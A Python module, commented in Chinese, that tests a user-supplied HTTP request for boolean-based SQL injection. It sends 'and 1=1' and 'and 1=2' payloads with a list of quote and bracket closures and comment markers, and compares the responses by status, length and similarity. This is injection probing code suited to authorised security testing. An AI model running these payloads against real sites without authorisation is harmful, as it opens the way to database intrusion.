""""SQL注入功能实现"""
from difflib import SequenceMatcher

from input_processing import input_process

CLOSURES = ["", "'", '"', ")", "')", '")', "'))", "%'"]
COMMENTS = ["-- ", "#"]

def SQL_closed_check():
    request_full = input("请输入完整请求（注入点用awa占位）:")

    #基准页
    base = send(request_full, "1")
    if base is None:
        print("基准请求失败，请检查格式")
        return False

    #确保页面反复请求可复现
    if not same_page(base, send(request_full, "1")):
        print("页面不稳定，无法判定")
        return False

    #闭合尝试
    for c in CLOSURES:
        for cm in COMMENTS:
            r_t = send(request_full, f"1{c} and 1=1 {cm}")
            r_f = send(request_full, f"1{c} and 1=2 {cm}")
            if r_t is None or r_f is None:
                continue

            if same_page(r_t, base) and not same_page(r_f, base):
                print(f"[+] 存在SQL注入,闭合为{c},注释符为{cm}")
                return True

    print("[-] 未检测到SQL注入")
    return False

def send(request_full, sql):
    """替换awa为闭合语句，并发送请求"""
    try:
        return input_process(request_full, sql)
    except Exception as e:
        print(f"请求异常:{e}")
        return None

def same_page(a,b):
    """判断两个响应是否为同一页面:状态码->长度->正文相似度"""
    if a is None or b is None:
        return False
    if a.status_code != b.status_code:
        return False
    la, lb = len(a.text), len(b.text)
    if abs(la - lb) > max(20, la * 0.02):
        return False
    return SequenceMatcher(None, a.text, b.text).ratio() > 0.98